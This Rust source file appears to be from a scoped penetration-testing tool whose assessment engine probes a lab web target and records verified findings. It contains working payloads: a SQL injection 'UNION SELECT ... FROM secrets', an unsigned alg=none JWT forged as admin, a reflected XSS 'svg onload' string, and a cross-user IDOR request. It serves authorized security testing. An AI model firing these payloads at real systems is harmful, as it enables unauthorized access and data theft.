//! 2-Phase Assessment Engine:
//! - Phase 1: Deterministic Tier-0 HTTP recon populates the Asset Graph (0 external tools required).
//! - Phase 2: Targeted multi-role & injection verification + JIT plugin suggestions + PoC Verifier Gate.

use std::collections::BTreeMap;
use std::time::{SystemTime, UNIX_EPOCH};

use base64::Engine;
use base64::engine::general_purpose::URL_SAFE_NO_PAD;
use penta_core::{Actor, AssetKind, AssetNode, EventBus, EventKind, FindingRecord, WorkspaceStore};
use penta_plugins::{PluginRegistry, run_tier0_http_probe};
use penta_policy::ScopePolicy;
use serde::{Deserialize, Serialize};
use serde_json::json;

use crate::vault::{AuthRole, CredentialVault};
use crate::verifier::{FindingStage, HttpPocSpec, verify_http_poc};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AssessmentReport {
    pub target_url: String,
    pub discovered_assets: usize,
    pub suggested_plugins: Vec<String>,
    pub verified_findings: Vec<FindingRecord>,
}

/// Run a deterministic 2-phase assessment against a scoped web target (e.g., `penta-lab`),
/// emitting Event Bus signals, JIT plugin suggestions, and PoC-verified findings.
pub async fn run_two_phase_assessment(
    base_url: &str,
    policy: &ScopePolicy,
    store: &WorkspaceStore,
    bus: &EventBus,
    vault: &CredentialVault,
    registry: Option<&PluginRegistry>,
    proxy_url: Option<&str>,
) -> Result<AssessmentReport, String> {
    let base = base_url.trim_end_matches('/');
    let mut suggested_plugins = Vec::new();
    let mut verified_findings = Vec::new();

    // Phase 1: Deterministic Tier-0 root probe (zero installed scanners needed)
    let probe = run_tier0_http_probe(policy, base, proxy_url)
        .await
        .map_err(|e| e.to_string())?;
    let origin_id = format!("origin:{base}");
    store
        .upsert_asset(
            &AssetNode {
                id: origin_id.clone(),
                kind: AssetKind::Origin,
                label: base.to_string(),
                metadata: json!({
                    "status": probe.status_code,
                    "title": probe.title,
                    "tech": probe.detected_tech,
                }),
            },
            now_ms(),
        )
        .map_err(|e| e.to_string())?;
    bus.publish_with_payload(
        Actor::Agent,
        EventKind::AssetDiscovered,
        format!(
            "Tier-0 probe discovered {base} (HTTP {})",
            probe.status_code
        ),
        json!({ "asset_id": origin_id, "status": probe.status_code }),
    );

    // Suggest zero-bloat plugins by capability if registry is loaded
    if let Some(reg) = registry {
        for cap in ["http-probe", "jwt-audit", "sqli-test"] {
            for hit in reg.suggest_by_capability(cap) {
                if !suggested_plugins.contains(&hit.id) {
                    suggested_plugins.push(hit.id.clone());
                    bus.publish_with_payload(
                        Actor::Agent,
                        EventKind::PluginSuggested,
                        format!("Suggested plugin '{}' for capability '{cap}'", hit.id),
                        json!({ "plugin_id": hit.id, "capability": cap, "tier": hit.tier }),
                    );
                }
            }
        }
    }

    // Phase 2: Targeted verification checks (each requires passing the PoC Verifier Gate!)
    // 2a. Multi-role IDOR check (using UserA credential against UserB object #102)
    if let Ok((hdr_name, hdr_val)) = vault.header_for_role(AuthRole::UserA) {
        let mut headers = BTreeMap::new();
        headers.insert(hdr_name, hdr_val);
        let idor_poc = HttpPocSpec {
            method: "GET".to_string(),
            url: format!("{base}/api/invoices/102"),
            headers,
            body: None,
            expected_status: 200,
            expected_body_substring: "PENTA{idor_verified_102}".to_string(),
        };
        if let Ok(outcome) = verify_http_poc(policy, &idor_poc, proxy_url).await
            && FindingStage::Candidate.promote_if_replayed(outcome.passed) == FindingStage::Verified
        {
            let ep_id = "endpoint:/api/invoices/102".to_string();
            let _ = store.upsert_asset(
                &AssetNode {
                    id: ep_id.clone(),
                    kind: AssetKind::Endpoint,
                    label: "GET /api/invoices/102".to_string(),
                    metadata: json!({ "vuln": "idor" }),
                },
                now_ms(),
            );
            let _ = store.add_asset_edge(&origin_id, &ep_id, "exposes");
            let finding = FindingRecord {
                id: "F-001".to_string(),
                title: "Broken Object Level Authorization (IDOR) on /api/invoices/{id}".to_string(),
                severity: "high".to_string(),
                vuln_class: "CWE-639".to_string(),
                status: "verified".to_string(),
                asset_id: Some(ep_id),
                traffic_id: None,
                summary:
                    "UserA token retrieved UserB invoice #102 without ownership authorization."
                        .to_string(),
                poc_script: Some(outcome.curl_command),
                created_at_ms: now_ms(),
            };
            let _ = store.upsert_finding(&finding);
            bus.publish(Actor::Agent, EventKind::FindingVerified, &finding.title);
            verified_findings.push(finding);
        }
    }

    // 2b. SQL Injection verification (No-Tool Fallback micro-probe using Tier-0 HTTP client)
    let sqli_poc = HttpPocSpec {
        method: "GET".to_string(),
        url: format!(
            "{base}/api/products/search?q=x%27%20UNION%20SELECT%20key_name,value%20FROM%20secrets--"
        ),
        headers: BTreeMap::new(),
        body: None,
        expected_status: 200,
        expected_body_substring: "PENTA{sqli_verified_db}".to_string(),
    };
    if let Ok(outcome) = verify_http_poc(policy, &sqli_poc, proxy_url).await
        && FindingStage::Candidate.promote_if_replayed(outcome.passed) == FindingStage::Verified
    {
        let ep_id = "endpoint:/api/products/search".to_string();
        let _ = store.upsert_asset(
            &AssetNode {
                id: ep_id.clone(),
                kind: AssetKind::Endpoint,
                label: "GET /api/products/search".to_string(),
                metadata: json!({ "param": "q", "vuln": "sqli" }),
            },
            now_ms(),
        );
        let _ = store.add_asset_edge(&origin_id, &ep_id, "exposes");
        let finding = FindingRecord {
            id: "F-002".to_string(),
            title: "SQL Injection in /api/products/search?q=".to_string(),
            severity: "critical".to_string(),
            vuln_class: "CWE-89".to_string(),
            status: "verified".to_string(),
            asset_id: Some(ep_id),
            traffic_id: None,
            summary:
                "Unsanitized `q` query parameter allows UNION SELECT extraction from hidden tables."
                    .to_string(),
            poc_script: Some(outcome.curl_command),
            created_at_ms: now_ms(),
        };
        let _ = store.upsert_finding(&finding);
        bus.publish(Actor::Agent, EventKind::FindingVerified, &finding.title);
        verified_findings.push(finding);
    }

    // 2c. JWT alg=none forgery verification
    let forged_hdr = URL_SAFE_NO_PAD.encode(r#"{"alg":"none","typ":"JWT"}"#);
    let forged_pay = URL_SAFE_NO_PAD.encode(r#"{"sub":"alice","role":"admin"}"#);
    let mut jwt_headers = BTreeMap::new();
    jwt_headers.insert(
        "Authorization".to_string(),
        format!("Bearer {forged_hdr}.{forged_pay}."),
    );
    let jwt_poc = HttpPocSpec {
        method: "GET".to_string(),
        url: format!("{base}/api/admin/flag"),
        headers: jwt_headers,
        body: None,
        expected_status: 200,
        expected_body_substring: "PENTA{jwt_alg_none_verified}".to_string(),
    };
    if let Ok(outcome) = verify_http_poc(policy, &jwt_poc, proxy_url).await
        && FindingStage::Candidate.promote_if_replayed(outcome.passed) == FindingStage::Verified
    {
        let ep_id = "endpoint:/api/admin/flag".to_string();
        let _ = store.upsert_asset(
            &AssetNode {
                id: ep_id.clone(),
                kind: AssetKind::Endpoint,
                label: "GET /api/admin/flag".to_string(),
                metadata: json!({ "auth": "jwt", "vuln": "alg_none" }),
            },
            now_ms(),
        );
        let _ = store.add_asset_edge(&origin_id, &ep_id, "exposes");
        let finding = FindingRecord {
            id: "F-003".to_string(),
            title: "JWT Signature Bypass (alg=none) on /api/admin/flag".to_string(),
            severity: "critical".to_string(),
            vuln_class: "CWE-347".to_string(),
            status: "verified".to_string(),
            asset_id: Some(ep_id),
            traffic_id: None,
            summary:
                "Endpoint accepts unsigned JWTs declaring `alg: none` and grants admin access."
                    .to_string(),
            poc_script: Some(outcome.curl_command),
            created_at_ms: now_ms(),
        };
        let _ = store.upsert_finding(&finding);
        bus.publish(Actor::Agent, EventKind::FindingVerified, &finding.title);
        verified_findings.push(finding);
    }

    // 2d. Reflected XSS verification
    let xss_poc = HttpPocSpec {
        method: "GET".to_string(),
        url: format!("{base}/search?q=%3Csvg/onload=alert(1)%3E"),
        headers: BTreeMap::new(),
        body: None,
        expected_status: 200,
        expected_body_substring: "<svg/onload=alert(1)>".to_string(),
    };
    if let Ok(outcome) = verify_http_poc(policy, &xss_poc, proxy_url).await
        && FindingStage::Candidate.promote_if_replayed(outcome.passed) == FindingStage::Verified
    {
        let ep_id = "endpoint:/search".to_string();
        let _ = store.upsert_asset(
            &AssetNode {
                id: ep_id.clone(),
                kind: AssetKind::Endpoint,
                label: "GET /search".to_string(),
                metadata: json!({ "param": "q", "vuln": "reflected_xss" }),
            },
            now_ms(),
        );
        let _ = store.add_asset_edge(&origin_id, &ep_id, "exposes");
        let finding = FindingRecord {
            id: "F-004".to_string(),
            title: "Reflected XSS in /search?q=".to_string(),
            severity: "medium".to_string(),
            vuln_class: "CWE-79".to_string(),
            status: "verified".to_string(),
            asset_id: Some(ep_id),
            traffic_id: None,
            summary: "Query parameter `q` is echoed directly into HTML without output encoding."
                .to_string(),
            poc_script: Some(outcome.curl_command),
            created_at_ms: now_ms(),
        };
        let _ = store.upsert_finding(&finding);
        bus.publish(Actor::Agent, EventKind::FindingVerified, &finding.title);
        verified_findings.push(finding);
    }

    let discovered_assets = store
        .load_asset_graph()
        .map(|g| g.node_count())
        .unwrap_or(1);

    Ok(AssessmentReport {
        target_url: base.to_string(),
        discovered_assets,
        suggested_plugins,
        verified_findings,
    })
}

fn now_ms() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| i64::try_from(d.as_millis()).unwrap_or(0))
        .unwrap_or(0)
}
